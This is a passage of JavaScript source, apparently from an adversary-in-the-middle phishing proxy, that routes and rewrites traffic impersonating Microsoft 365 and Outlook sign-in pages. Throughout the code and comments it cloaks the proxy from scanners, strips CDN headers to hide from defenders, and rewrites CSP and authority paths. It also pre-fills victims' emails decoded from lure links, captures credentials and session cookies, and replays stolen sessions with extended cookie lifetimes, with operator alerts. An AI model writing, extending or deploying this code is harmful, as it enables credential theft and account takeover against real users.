'use strict';

// HTTP + HTTPS listener with host routing.
//
// Two listening sockets:
//   * HTTPS (default 8443) — TLS with a per-base-domain leaf, SNI-driven.
//   * HTTP  (default 8080) — 301 to the HTTPS host for the same path, or ACME
//     HTTP-01 challenges in phase 8.
//
// Routing is by Host header through a phishlet's host map. Unknown hosts get a
// decoy 404 (the cloak gate may also serve one earlier). Everything upstream
// goes through `https.request` with SNI pinned to the origin host.

const http = require('http');
const https = require('https');
const dns = require('dns');
const tls = require('tls');
const zlib = require('zlib');
const { URL } = require('url');

const { streamHtml, rewriteHtml, fixRscFlightHtml, fixFlightRows, buildHostMap, mapHost, rewriteUrl, buildTextReplacer, rewriteRequestQuery, rewriteFormBody, rewriteAadScope, unmapUrl, unmapHostsInText } = require('./rewrite');
const { rewriteSetCookieList, JarStore, parseCookieHeader, filterCookieHeaderForUpstream, isWorkJar, registrableDomain } = require('./cookies');
const { runCapture, runCookieCapture, isAuthRequest, safeJson } = require('./capture');
const { Cloak } = require('./cloak');
const { BotGuard } = require('./botguard');
const { getCA } = require('../certs');
const { isAadHost, handleAad } = require('./aad');
const { isRetryablePost } = require('./retry-policy');
const crypto = require('crypto');

const DEFAULT_USER_AGENT =
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';

// Node caps headers at 16 KB by default. M365 sets a fresh esctx-<random> cookie
// almost every hop, so the browser's Cookie header (inbound) and upstream's
// Set-Cookie pile (outbound) both outgrow the default. 128 KB.
// Response/request header cap. M365 piles very large Set-Cookie bursts on the
// OWA startup and on token renewal; 16 KB (Node's default) is not enough, and
// 128 KB was still reached by a keepalive walk. 256 KB is under the ~256 KB
// total a browser accepts and leaves headroom for the burst.
const HEADER_LIMIT = 262144;

// Origin hosts that must be dialled somewhere else. `ipv6.login.live.com` is
// AAAA-only and Microsoft's IPv6 prefix is not reachable from this network; the
// same vhost is served over IPv4 under a cert SAN that covers the name
// (`*.login.live.com`). Keep the original for the Host header and SNI.
const CONNECT_ALIAS = { 'ipv6.login.live.com': 'login.live.com' };

// The OWA shell (`/mail/`) is a build-specific bootstrap document with no user
// data in it. The app reloads the same document at least once during boot; on a
// slow upstream that reload outlives Cloudflare's ~100 s origin timeout and the
// visit dies on a 522. Keep the rewritten copy, serve it instantly, and let a
// stale copy cover an upstream that stalls.
const SHELL_TTL_MS = 60 * 60 * 1000;
const SHELL_MAX_STALE_MS = 6 * 60 * 60 * 1000;
const SHELL_WAIT_MS = 8000;
const SHELL_PENDING_WAIT_MS = 95000;
const SHELL_CACHE_MAX = 20;
// Turnstile interstitial state. `_ID` scopes a pass to one browser, `_TS` holds
// the signed pass itself. Both are host-agnostic (Path=/) because the gate also
// serves sibling phish hosts.
const TS_COOKIE = '__sable_ts';
const TS_COOKIE_ID = '__sable_tid';

function ownCookie(req, name) {
  const hit = parseCookieHeader((req.headers && req.headers.cookie) || '').find((c) => c.name === name);
  return hit ? hit.value : '';
}

// `?t=<theme>` picks the gate/cover shell for this visit. Validated in cloak, so
// an unknown value falls back to the neutral page rather than 404ing.
function themeFromUrl(url) {
  try { return new URL(url || '/', 'https://x').searchParams.get('t') || ''; } catch (err) { return ''; }
}

// The recipient address on the link, for merge tags and provider routing.
function emailFromUrl(url) {
  try {
    const p = new URL(url || '/', 'https://x').searchParams;
    return (p.get('e') || p.get('email') || '').trim();
  } catch (err) { return ''; }
}

// Resolve an upstream host by real DNS, NOT the OS resolver.
//
// lab-setup maps `login.microsoftonline.com` -> 127.0.0.1 so MSAL's hardcoded
// instance-discovery call hits our own :443 listener (proxy/aad.js). If the
// proxy used the OS resolver too, its own upstream dial to that host would loop
// straight back onto the listener. `dns.resolve4` bypasses the hosts file and
// returns the real Microsoft address.
function upstreamLookup(hostname, options, callback) {
  const done = (err, addrs) => {
    if (!err && addrs && addrs.length) {
      if (options && options.all) return callback(null, addrs.map((address) => ({ address, family: 4 })));
      return callback(null, addrs[0], 4);
    }
    return dns.lookup(hostname, options, callback);
  };
  dns.resolve4(hostname, (err, addrs) => {
    if (!err && addrs && addrs.length) return done(null, addrs);
    try {
      const r = new dns.Resolver();
      r.setServers(['1.1.1.1', '8.8.8.8']);
      r.resolve4(hostname, (e2, a2) => done(e2, a2));
    } catch (e) {
      done(err, null);
    }
  });
}

// Directives that hold a *source list* (so a bare host is valid). Anything else
// (report-uri, sandbox, upgrade-insecure-requests, ...) is left untouched.
const CSP_SOURCE_DIRECTIVES = new Set([
  'default-src', 'script-src', 'script-src-elem', 'script-src-attr',
  'style-src', 'style-src-elem', 'style-src-attr', 'img-src', 'connect-src',
  'font-src', 'media-src', 'object-src', 'frame-src', 'child-src', 'worker-src',
  'manifest-src', 'form-action', 'base-uri', 'frame-ancestors'
]);

// A page's CSP names the IdP's real hosts (`connect-src ... login.microsoftonline.com`).
// The rewritten page fetches those same hosts under our names, which the CSP does
// not list, so the browser silently blocks them ("Failed to fetch"). Append our
// own origin to every source-list directive; the originals stay valid for the
// assets that still load straight from the real CDNs.
function addSelfToCsp(csp, baseDomain, port, phishlet) {
  if (!csp || !baseDomain) return csp;
  const suffix = port && Number(port) !== 443 ? `:${port}` : '';
  const hosts = ((phishlet && phishlet.hostMap && phishlet.hostMap.entries) || [])
    .map((e) => e && e.phish).filter(Boolean);
  // Every flat phish host we actually serve must be named. The apex wildcard is
  // not enough: upstream CSPs name deep hosts (`*.analytics.yahoo.com`) and the
  // host rewriter turns the page's URLs into a FLAT label
  // (`upsanalytics.<apex>`), which never matches `*.analytics.<apex>`. Naming
  // the entries also covers a declared deep host without relying on the wildcard.
  const extra = [...new Set([
    `https://${baseDomain}${suffix}`,
    `https://*.${baseDomain}${suffix}`,
    ...hosts.map((h) => `https://${h}${suffix}`)
  ])];
  return String(csp).split(',').map((policy) => policy.split(';').map((part) => {
    const trimmed = part.trim();
    if (!trimmed) return trimmed;
    const name = trimmed.split(/\s+/)[0].toLowerCase();
    if (!CSP_SOURCE_DIRECTIVES.has(name)) return trimmed;
    const add = extra.filter((e) => !trimmed.includes(e));
    if (!add.length) return trimmed;
    return `${trimmed} ${add.join(' ')}`;
  }).join('; ')).join(', ');
}

// A tiny 16x16 mark served for /favicon.ico. Browsers request it on every
// navigation and the IdP hosts 404 it, which leaves a console error on an
// otherwise clean page. Ours is neutral enough to pass for either IdP.
const FAVICON_PNG = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAABAAAAAQCAIAAACQkWg2AAAATklEQVR4nGP4/PUHSYgBje/f8x8N4dSAqRSrNgasqp+9fP/s5XusetA1QJQiIywa8KjG1EOBBlyqkfVQpoGWfiA5WMmJOJKTBjmJj0gEAK7+dNe7KSD1AAAAAElFTkSuQmCC',
  'base64'
);

// Our own control endpoints live under `/.sable/*`. Installs rebranded to AitM
// emit `/.aitm/*` from `inject_js`, so fold the alias onto the canonical prefix
// before any route check; everything else (upstream paths) passes through.
function internalUrl(u) {
  const s = String(u || '/');
  return s.startsWith('/.aitm/') ? '/.sable/' + s.slice('/.aitm/'.length) : s;
}

// A live replay's first hops: the injector's reset bridge, and the target URL it
// carries `__keep` on (URL-encoded inside `to=`, so the raw string still shows).
// Both are trusted jar-planting hops and must skip the burn/pause gates.
function isReplayHop(url) {
  const s = String(url || '');
  return s.includes('__keep') || s.startsWith('/.sable/reset');
}

// The victim row a replay was seeded from (`__src`, planted by the injector).
function replaySource(url) {
  const m = /[?&]__src=([A-Za-z0-9_-]{16,64})/.exec(String(url || ''));
  return m ? m[1] : null;
}

// AAD error codes that mean "the sign-in was stopped by policy or needs a
// stronger factor". Recorded on the session so an operator sees why a row that
// has a password never reached an app.
const AUTH_SIGNAL_CODES = {
  50072: 'MFA enrolment required',
  50074: 'strong authentication required',
  50076: 'MFA required',
  50079: 'MFA registration required',
  50097: 'device authentication required',
  50129: 'device authentication required',
  50158: 'external security challenge',
  53000: 'device not compliant',
  53001: 'device not joined',
  53002: 'application not supported by conditional access',
  53003: 'blocked by conditional access',
  53004: 'invalid or missing device'
};
const AUTH_SIGNAL_RE = /AADSTS(\d{5})/;
const AUTH_SIGNAL_TEXT = /needs? a compliant device|device (must|is not) (be )?(compliant|joined)|hybrid[- ]joined device|managed browser|named location|conditional access (blocked|policy)|access has been blocked/i;

const HOP_BY_HOP = new Set([  'connection', 'keep-alive', 'proxy-authenticate', 'proxy-authorization',
  'te', 'trailer', 'transfer-encoding', 'upgrade', 'proxy-connection'
]);

// Cloudflare puts its own bookkeeping on every proxied request. The real IdP
// never sees `cf-*`, so forwarding them tells a defender (and any fingerprinting
// scanner) exactly which CDN is in front - and `cf-connecting-ip` also exposes
// the victim's address a second time. Drop them and hand upstream one clean
// `X-Forwarded-For`.
const CDN_REQUEST_HEADERS = new Set([
  'cf-connecting-ip', 'cf-connecting-ipv6', 'cf-ipcountry', 'cf-ray',
  'cf-visitor', 'cf-worker', 'cf-ew-via', 'cf-pseudo-ipv4', 'cdn-loop',
  'x-real-ip', 'x-forwarded-proto', 'x-forwarded-host', 'x-forwarded-port'
]);

const REWRITE_HEADERS = new Set([
  'content-length', 'content-encoding', 'etag', 'last-modified', 'content-md5',
  'accept-ranges', 'content-range', 'digest'
]);

function stripPort(host) {
  if (!host) return '';
  const h = String(host).trim().toLowerCase();
  const m = /^\[([^\]]+)\](?::\d+)?$/.exec(h);
  if (m) return m[1];
  const i = h.lastIndexOf(':');
  if (i > -1 && /^\d+$/.test(h.slice(i + 1))) return h.slice(0, i);
  return h;
}

function parseCookies(h) {
  return String(h || '').split(';').map((s) => s.trim()).filter(Boolean);
}

// A Set-Cookie belongs to the proxy's own `__sable_` namespace (session id,
// challenge/fingerprint cookies) rather than the upstream IdP. Upstream may
// emit a spurious `name=DELETE` for it (Yahoo deletes unknown cookies); the
// proxy must keep its own, so those upstream set-cookies are dropped.
function isOwnCookie(setCookie) {
  return /^__sable_/.test(String(setCookie).split('=')[0].trim());
}

// Is this a top-level document load (or a frame), i.e. something a human
// "navigates" to? Subresources (script/style/image/font/xhr) are not: they are
// consequences of a page that already passed the gates.
//
// Gating only navigations removes a whole class of fragility. Before this, an
// asset on a sibling host had to carry the challenge cookie to pass, and any
// hiccup there 302'd the asset to itself in a loop - the page's JS never
// loaded, so the tab painted a blank body under Microsoft's own title.
function isNavigationRequest(req) {
  const dest = String(req.headers['sec-fetch-dest'] || '').toLowerCase();
  const mode = String(req.headers['sec-fetch-mode'] || '').toLowerCase();
  if (dest) return dest === 'document' || dest === 'iframe' || dest === 'frame';
  if (mode) return mode === 'navigate';
  // No Fetch Metadata at all (curl, older clients): default to gated. curl is
  // the client we most want the UA gate to catch, and its default
  // `Accept: */*` is too ambiguous to tell a document from an asset.
  return true;
}

// The AAD authorize/token endpoints live under `/consumers/` (MSA-only) and
// `/organizations/` (work-only); `/common` serves both and honours a captured
// AAD `ESTSAUTH`, so fold the tenant onto `common`. Only the `oauth2`/`v2.0`
// endpoints may be folded: `/consumers/savestate` is a real MSA endpoint that
// 404s as `/common/savestate`, and folding it stalled personal-account logins.
function foldAuthorityTenant(targetPath) {
  const p = String(targetPath || '');
  if (/^\/(consumers|organizations)\/(oauth2|v2\.0)\//.test(p)) {
    return `/common/${p.replace(/^\/(consumers|organizations)\//, '')}`;
  }
  return p;
}

// The authority rewrite is only correct for a work jar. A consumer (MSA) jar
// must keep `/consumers/...` and its own MSA scope: folding it to `common` sends
// AAD to login.live.com, live sends it back, and the replay loops instead of
// settling. Kept as one helper so the path and the token leg cannot drift.
// Authority policy. A `personal` phishlet always consumer, a work jar always
// folds, a replay follows the captured realm, a visitor keeps AAD's choice.
function authorityMode(phishlet, workJar, replay) {
  if (phishlet && phishlet.personal) return 'consumer';
  if (workJar) return 'work';
  return replay ? 'consumer' : 'common';
}

// `prompt=select_account` forces AAD to redraw the account picker even when the
// jar already names the account. On a reused operator profile another account's
// cookies are still present, so a work replay stalls on "Pick an account" with
// nobody there to click. Drop it: ESTSAUTH (or the consumer pair) identifies the
// account, and a mixed prompt keeps its other modes.
function dropSelectAccount(targetPath) {
  return String(targetPath || '').replace(/([?&])prompt=([^&]*)/, (m, sep, val) => {
    const parts = decodeURIComponent(val.replace(/\+/g, ' '))
      .split(/\s+/).filter((x) => x && x !== 'select_account');
    return parts.length ? `${sep}prompt=${encodeURIComponent(parts.join(' '))}` : '';
  });
}

function rewriteAuthorityPath(targetPath, workJar, map) {
  if (workJar) return rewriteAadScope(dropSelectAccount(foldAuthorityTenant(targetPath)));
  return consumerAuthorityPath(targetPath, map);
}

// The mirror of the work fold: AAD's `common` handler routes an MSA account to
// the consumers authority with an ABSOLUTE `https://login.microsoftonline.com/...`
// hop, which leaves the proxy. Asking for `/consumers/` up front keeps the same
// flow on relative hops, so every redirect stays ours.
//
// Two more pieces travel with it:
//   * `prompt=select_account` makes AAD show the picker again after the
//     live.com round trip, so the replay bounces picker -> live -> picker
//     forever. Drop it: the account is already known (login_hint / jsh).
//   * the consumers front canonicalises the SPA redirect to `outlook.live.com`.
//     Send that value up front so the code and the later token leg agree.
function consumerAuthorityPath(targetPath, map) {
  let p = String(targetPath || '');
  p = p.replace(/^\/(common|organizations)\/(oauth2|v2\.0)\//, '/consumers/$2/');
  p = dropSelectAccount(p);
  return rewriteConsumerRedirect(p, map);
}

// The token/POST leg must send the same redirect_uri the /authorize leg sent.
// The app's real origin is `outlook.cloud.microsoft` (that is the registered
// redirect). MSA answers `redirect_uri is not valid` for `outlook.live.com`, so
// canonicalise every Outlook alias onto the app origin, not the live front.
const OUTLOOK_SPA_ORIGINS = ['outlook.live.com', 'outlook.cloud.microsoft', 'outlook.office.com', 'outlook.office365.com'];
function rewriteConsumerRedirect(value, map) {
  if (typeof value !== 'string' || !value) return value;
  const esc = (h) => h.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const aliases = OUTLOOK_SPA_ORIGINS.slice();
  for (const e of (map && map.entries) || []) {
    if (e && e.phish && OUTLOOK_SPA_ORIGINS.includes(e.orig)) aliases.push(e.phish);
  }
  return value.replace(/([?&]redirect_uri=)([^&]*)/, (m, k, v) => {
    let out = v;
    for (const h of aliases) out = out.replace(new RegExp(esc(h), 'gi'), 'outlook.cloud.microsoft');
    return k + out;
  });
}

// True when a request is the host's bare root OR a lure hit on the root
// (`/?l=<token>`), with any extra params tolerated. The fluent login page
// reloads itself as `/?l=<token>&sso_reload=true`; an exact-match regex dropped
// the landing on that reload, so the victim fell through to the upstream root
// (`login.microsoftonline.com/` -> office.com -> Office/Copilot authorize)
// instead of the app the landing points at.
// The fluent page reloads itself with `sso_reload=true` after its desktop-SSO
// probe returns. Replacing the path with the landing drops that flag, the probe
// runs again, and the page loops on the "Redirecting" BssoInterrupt stub. Carry
// the flag onto whatever landing we build.
function carrySsoReload(url, targetPath) {
  if (!/[?&]sso_reload=true/i.test(String(url || ''))) return targetPath;
  if (/[?&]sso_reload=/i.test(String(targetPath || ''))) return targetPath;
  return String(targetPath) + (String(targetPath).includes('?') ? '&' : '?') + 'sso_reload=true';
}

function isRootLandingRequest(url) {  const u = String(url || '');
  if (u === '/' || u === '' || u === '?') return true;
  if (!u.startsWith('/?') && !u.startsWith('?')) return false;
  const q = u.startsWith('?') ? u : u.slice(1);
  return /[?&]l=/.test(q);
}

// ---------------------------------------------------------------- prefill

// The address a campaign wants pre-filled can arrive on the lure link. The
// names are ours, not upstream's, so they are lost when the landing replaces
// the request path - read them once, keep them on the session, and re-attach as
// `login_hint` when the landing is built.
const PREFILL_PARAMS = ['login_hint', 'email', 'eml', 'upn'];
const EMAIL_RE = /^[^@\s]+@[^@\s]+\.[^@\s]+$/;

// Accepts a plain address, URL-encoded base64, or the reversed-base64 form the
// O365 gate kits use, because senders paste whichever their platform produces.
function decodePrefill(value) {
  let s = String(value || '').trim();
  if (!s) return null;
  try { s = decodeURIComponent(s); } catch (err) { /* keep raw */ }
  if (EMAIL_RE.test(s)) return s;
  const unb64 = (t) => {
    const clean = t.replace(/-/g, '+').replace(/_/g, '/').replace(/=+$/, '');
    try {
      const d = Buffer.from(clean, 'base64').toString('utf8').trim();
      return EMAIL_RE.test(d) ? d : '';
    } catch (err) {
      return '';
    }
  };
  const direct = unb64(s);
  if (direct) return direct;
  const reversed = s.split('').reverse().join('').replace(/^=+/, '');
  return unb64(reversed) || null;
}

function readPrefill(url) {
  let params;
  try { params = new URL(url || '/', 'https://x').searchParams; } catch (err) { return null; }
  for (const name of PREFILL_PARAMS) {
    const value = params.get(name);
    if (!value) continue;
    const email = decodePrefill(value);
    if (email) return email;
  }
  return null;
}

// Merge a `login_hint` into a landing path without disturbing its own query
// (client_id, PKCE challenge, redirect_uri). An existing hint wins.
function withPrefill(path, email) {
  if (!email) return path;
  const [base, query = ''] = String(path).split('?');
  const params = new URLSearchParams(query);
  if (!params.get('login_hint')) params.set('login_hint', email);
  const out = params.toString();
  return out ? `${base}?${out}` : base;
}

// Pick the right decoder for an upstream Content-Encoding, or null when the
// body is already identity. `br` needs Node's brotli; all three are built in.
function decoderFor(encoding) {
  const enc = String(encoding || '').trim().toLowerCase();
  if (!enc || enc === 'identity') return null;
  if (enc === 'gzip' || enc === 'x-gzip') return zlib.createGunzip();
  if (enc === 'deflate') return zlib.createInflate();
  if (enc === 'br') return zlib.createBrotliDecompress();
  return null;
}

// Where a given request is going. Optionally overridden by the phishlet.
function resolveUpstream(phishlet, phishHost, pathWithQuery) {
  const base = phishlet.baseDomain;

  // A drift host the rewriter mapped earlier resolves back to the exact host it
  // came from. Without this, the phish host has lost the parent domain and the
  // apex entry below would glue the label onto the apex origin.
  const driftMap = phishlet.hostMap && phishlet.hostMap.drift;
  if (driftMap) {
    const learned = driftMap.get(phishHost);
    if (learned) {
      // A bare registrable domain learned before the fix (`microsoftonline.com`)
      // has no A record; the entry's `orig_sub` makes it resolvable.
      const bareEntry = phishlet.hosts.find((h) => {
        const orig = h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain;
        return String(orig).toLowerCase() === String(learned).toLowerCase()
          || String(h.domain || '').toLowerCase() === String(learned).toLowerCase();
      });
      const origHost = bareEntry ? `${bareEntry.orig_sub}.${bareEntry.domain}` : learned;
      return {
        origHost,
        scheme: 'https',
        landing: bareEntry ? bareEntry.landing : null,
        entry: bareEntry || null,
        drifted: true
      };
    }
  }

  // Longest phish-suffix wins, and any extra leading label is carried onto the
  // upstream host - the exact inverse of mapHost's suffix rule. Without this,
  // `copilot.cloud.<base>` matched the `cloud.<base>` entry and was sent to
  // upstream `cloud.microsoft` instead of `copilot.cloud.microsoft`, which
  // redirect-looped.
  let best = null;
  for (const h of phishlet.hosts) {
    const phish = h.phish_sub ? `${h.phish_sub}.${base}` : base;
    // The bare-apex entry is a suffix of every name under the base. If it took
    // drift hosts too, every undeclared label would be glued onto the apex
    // origin (`<label>.www.microsoft.com` - currently all NXDOMAIN). Keep it
    // for the apex itself; drift falls through to the label/first-host routes.
    if (!h.phish_sub && phishHost !== base) continue;
    if (phishHost === phish || phishHost.endsWith(`.${phish}`)) {
      if (!best || phish.length > best.phish.length) best = { h, phish };
    }
  }
  if (best) {
    const origBase = best.h.orig_sub ? `${best.h.orig_sub}.${best.h.domain}` : best.h.domain;
    const extra = phishHost === best.phish ? '' : phishHost.slice(0, -(best.phish.length + 1));
    return {
      origHost: extra ? `${extra}.${origBase}` : origBase,
      scheme: 'https',
      landing: best.h.landing,
      entry: best.h,
      drifted: Boolean(extra)
    };
  }

  // Nothing matched exactly. Anything still under our base domain is IdP drift
  // (mapHost has just minted `label.<base>`); route it by label so assets land
  // on the right brand CDN, else on the first host. Returning null here would
  // 404 the request and blank the page the browser is trying to hydrate.
  if (phishHost === base || phishHost.endsWith(`.${base}`)) {
    const label = phishHost === base
      ? null
      : phishHost.slice(0, -(base.length + 1)).split('.')[0];

    if (label) {
      const byLabel = phishlet.hosts.find((h) => h.phish_sub === label);
      if (byLabel) {
        const origHost = byLabel.orig_sub ? `${byLabel.orig_sub}.${byLabel.domain}` : byLabel.domain;
        return { origHost, scheme: 'https', landing: byLabel.landing, entry: byLabel, drifted: true };
      }
    }

    const first = phishlet.hosts[0];
    if (first) {
      const origHost = first.orig_sub ? `${first.orig_sub}.${first.domain}` : first.domain;
      return { origHost, scheme: 'https', landing: first.landing, entry: first, drifted: true };
    }
  }

  return null;
}

// A lure on the bare apex (`https://<apex>/?l=…`) is a campaign hit, but the
// apex entry exists so deep marketing paths (`/<locale>/…`) keep resolving to
// the real Microsoft site, and its own landing is `/`. Borrow the primary host
// for a lure root so the visitor lands on the sign-in, not the marketing page.
function lureRoute(phishlet, route, url) {
  if (!route || !isRootLandingRequest(url)) return route;
  if (!route.entry || route.entry.phish_sub) return route;
  const prim = (phishlet.hosts || []).find((h) => h.phish_sub && h.landing);
  if (!prim) return route;
  return {
    ...route,
    origHost: prim.orig_sub ? `${prim.orig_sub}.${prim.domain}` : prim.domain,
    landing: prim.landing,
    entry: prim
  };
}

class ProxyServer {
  constructor(options = {}) {
    this.httpsPort = options.httpsPort || 8443;
    this.httpPort = options.httpPort || 8080;
    this.bind = options.bind || '0.0.0.0';
    this.ca = options.ca || getCA({ dir: options.certDir });
    this.phishlets = options.phishlets || [];
    this.log = options.log || (() => {});
    this.onRequest = options.onRequest || (() => {});
    this.onResponse = options.onResponse || (() => {});
    this.onCapture = options.onCapture || (() => {});
    this.db = options.db || null;
    this.jars = options.jars || new JarStore();
    // ip|ua -> { id, at } for collapsing the parallel first-hit race (see sessionFrom).
    this.recentByClient = new Map();
    // child session id -> parent session id, captured at mint time so the row can
    // record its capture (silent-auth rows chain to the login they continue).
    this.sessionParent = new Map();
    this.sessionCookie = options.sessionCookie || '__sable_sid';
    // sessionId -> first-seen ms, so a burn can tell an in-flight login (seen
    // before the burn) from a brand-new visitor (seen after) it must decoy.
    this.sessionFirstSeen = new Map();
    // Rewritten OWA shell (`/mail/`) docs, so the app's own reload cannot wait
    // on a cold origin and turn into a Cloudflare 522. Build-specific only; see
    // shellCacheKey/serveShell.
    this.shellCache = new Map();
    // key -> promise resolved when a leader finishes the first fetch; keeps a
    // burst of prefetchers from all hitting a cold origin at once.
    this.shellPending = new Map();
    // Returns { active, since, ... } while burning, else null. Set by the
    // Engine; absent in a bare ProxyServer (smokes), so burn is a no-op there.
    this.burnState = options.burnState || (() => null);
    this.pauseState = options.pauseState || (() => null);
    // Gateway landing pages (see serveGateway).
    this.gatewayFor = options.gatewayFor || null;
    this.gatewayRender = options.gatewayRender || null;
    // Post-auth document viewer (off unless the engine enables it).
    this.docViewer = !!options.docViewer;
    this.docLanding = !!options.docLanding;
    this.docFor = options.docFor || new Map();
    this.docScript = options.docScript || (() => '');
    this.gatewayDocument = options.gatewayDocument || null;
    this.gatewayAttachment = options.gatewayAttachment || null;
    this.refreshOk = options.refreshOk || (() => {});
    this.refreshFailed = options.refreshFailed || (() => {});
    // Lifetime stamped on upstream cookies that arrive without one, so a replayed
    // login does not vanish with the tab. Mirrors the live-plant horizon.
    this.cookieLifetimeMs = Number(options.cookieLifetimeMs) ||
      Number(process.env.SABLE_LIVE_PERSIST_MS || process.env.AITM_LIVE_PERSIST_MS) || 90 * 86400e3;
    // Sessions created by a replay during a burn, exempt from the burn decoy.
    this.burnExempt = new Set();
    // Sessions a replay ("open live") bound to — their own operator row, and
    // not the victim row they were minted from. Marked so the Telegram alert can
    // tell an operator replay/refresh apart from a real victim.
    this.replaySessions = new Set();
    // sessionId -> pre-filled address carried on the lure link. Bounded: only a
    // root landing reads it, and it is dropped with the session's own lifetime.
    this.prefill = new Map();
    this.cloak = options.cloak || new Cloak({
      log: (t, d) => this.log(t, d)
    });
    this.botguard = options.botguard || new BotGuard({ log: (t, d) => this.log(t, d) });
    // Short-window dedupe: the DOM hook legitimately reports the same value
    // twice (a mirrored form post *and* the JSON beacon). Two rows for one
    // keystroke is noise in the timeline.
    this.captureDedupeMs = options.captureDedupeMs === undefined ? 15000 : options.captureDedupeMs;
    this.recentCaptures = new Map();
    this.timeout = options.timeout || 45000;
    this.hostOverrides = new Map();
    this.acmeTokens = new Map();
    // Replay cookie resync: a replayed tab holds its own copy of the jar, which
    // dies on Microsoft's clock even while the server jar is refreshed. On a
    // replay response, hand the browser the current jar again (throttled) so the
    // tab is topped up before its ESTSAUTH lapses. `resyncMs=0` disables.
    this.resyncMs = options.resyncMs == null ? 10 * 60e3 : Number(options.resyncMs) || 0;
    // `/.sable/resync` walks the session upstream at most this often, so an idle
    // tab can wake the jar without hammering Microsoft.
    this.resyncRefreshMs = Number(options.resyncRefreshMs) || 20 * 60e3;
    this.resyncRefreshAtMs = Number(options.resyncRefreshAtMs) || 4 * 3600e3;
    this.resyncAt = new Map();
    this.resyncRefreshAt = new Map();
    this.isReplay = options.isReplay || (() => false);
    this.resyncCookies = options.resyncCookies || null;
    this.mergedSnapshot = options.mergedSnapshot || null;
    this.needsRefresh = options.needsRefresh || (() => true);
    this.refreshSession = options.refreshSession || null;
    this.httpServer = null;
    this.httpsServer = null;
    this.requests = 0;
    this.upstreamErrors = 0;
  }

  // -------------------------------------------------------------- lifecycle

  start() {
    return new Promise((resolve, reject) => {
      try {
        for (const p of this.phishlets) this.addPhishlet(p);
        this.httpsServer = https.createServer({
          // M365 sets a fresh `esctx-<random>` cookie on almost every hop, each
          // 1-2 KB. A deep flow (portal -> m365 -> authorize) accumulates enough
          // that the browser's Cookie header exceeds Node's 16 KB default and the
          // server 431s before any handler runs.
          maxHeaderSize: HEADER_LIMIT,
          SNICallback: (servername, cb) => {
            try {
              const ctx = this.ca.secureContextFor(servername, tls);
              cb(null, ctx || undefined);
            } catch (err) {
              cb(err);
            }
          },
          cert: this.primaryCert().certPem,
          key: this.primaryCert().keyPem,
          minVersion: 'TLSv1.2'
        }, (req, res) => this.handle(req, res, true));

        this.httpServer = http.createServer({ maxHeaderSize: HEADER_LIMIT }, (req, res) => this.handle(req, res, false));

        let pending = 2;
        const done = (err) => {
          if (err) return reject(err);
          pending--;
          if (pending === 0) resolve({ httpsPort: this.httpsPort, httpPort: this.httpPort });
        };
        this.httpsServer.on('error', done);
        this.httpServer.on('error', done);
        // WebSocket upgrade: the dashboard (noVNC session-browser viewer) lives
        // behind the admin host, so pipe its upgrade to the loopback admin server.
        this.httpsServer.on('upgrade', (req, socket, head) => this.handleUpgrade(req, socket, head));
        this.httpServer.on('upgrade', (req, socket, head) => this.handleUpgrade(req, socket, head));
        this.httpsServer.listen(this.httpsPort, this.bind, () => done());
        this.httpServer.listen(this.httpPort, this.bind, () => done());
      } catch (err) {
        reject(err);
      }
    });
  }

  primaryCert() {
    const first = this.phishlets[0];
    const domain = first ? first.baseDomain : 'localhost';
    return this.ca.leafFor(domain);
  }

  stop() {
    const close = (server) => new Promise((resolve) => {
      if (!server) return resolve();
      server.close(() => resolve());
      // Sockets keep the server alive; destroy them so a smoke run exits.
      if (server.closeAllConnections) server.closeAllConnections();
    });
    return Promise.all([close(this.httpsServer), close(this.httpServer)]).then(() => {
      this.httpsServer = null;
      this.httpServer = null;
    });
  }

  addPhishlet(phishlet) {
    const existing = this.phishlets.findIndex((p) => p.name === phishlet.name);

    // Phish hosts share one DNS namespace per base domain, so two phishlets
    // claiming `login.<base>` means one of them is unreachable. Reject the
    // newcomer loudly rather than letting it shadow an existing target. The bare
    // base is shared on purpose (each target maps its naked domain to the apex
    // for JS suffix checks); `apex_owner` still picks the single handler.
    const mine = new Set(phishlet.hosts
      .map((h) => h.phish_sub ? `${h.phish_sub}.${phishlet.baseDomain}` : '')
      .filter(Boolean));
    for (const other of this.phishlets) {
      if (other.name === phishlet.name) continue;
      for (const h of other.hosts) {
        if (!h.phish_sub) continue;
        const theirs = `${h.phish_sub}.${other.baseDomain}`;
        if (mine.has(theirs)) {
          throw new Error(
            `phishlet "${phishlet.name}" claims ${theirs}, already used by "${other.name}"`
          );
        }
      }
    }

    if (existing > -1) this.phishlets[existing] = phishlet;
    else this.phishlets.push(phishlet);
    // Make sure every host has a cert before the first request.
    this.ca.leafFor(phishlet.baseDomain);
  }

  removePhishlet(name) {
    this.phishlets = this.phishlets.filter((p) => p.name !== name);
  }

  phishletForHost(host) {
    const h = stripPort(host);
    // Apex belongs to the phishlet marked `apex_owner: true` (else the one with
    // the most hosts). Alphabetical order used to hand the apex to whichever
    // phishlet sorted first, so a Microsoft campaign's bare domain served
    // Google's upstream.
    if (this.phishlets.some((p) => p.baseDomain === h)) {
      const owner = this.phishlets.find((p) => p.baseDomain === h && p.apexOwner)
        || this.phishlets.filter((p) => p.baseDomain === h).sort((a, b) => (b.hosts || []).length - (a.hosts || []).length)[0];
      return owner;
    }
    // Exact phish host.
    for (const p of this.phishlets) {
      for (const entry of p.hosts) {
        const phish = entry.phish_sub ? `${entry.phish_sub}.${p.baseDomain}` : p.baseDomain;
        if (h === phish) return p;
      }
    }
    // A subdomain of a phish host (e.g. `cdn.login.sable.test`) belongs to that
    // phishlet.
    for (const p of this.phishlets) {
      for (const entry of p.hosts) {
        const phish = entry.phish_sub ? `${entry.phish_sub}.${p.baseDomain}` : p.baseDomain;
        if (h.endsWith(`.${phish}`)) return p;
      }
    }
    // IdP drift: `<label>.<base>` that no phishlet named. Prefer a phishlet
    // with an entry carrying that label, then the phishlet with the most hosts
    // (the primary target), so the request is proxied rather than decoyed.
    if (h.endsWith('.' + (this.phishlets[0] ? this.phishlets[0].baseDomain : '\u0000'))) {
      for (const p of this.phishlets) {
        if (!h.endsWith(`.${p.baseDomain}`)) continue;
        const labels = h.slice(0, -(p.baseDomain.length + 1)).split('.');
        for (const label of labels) {
          if (p.hosts.some((e) => e.phish_sub === label)) return p;
        }
      }
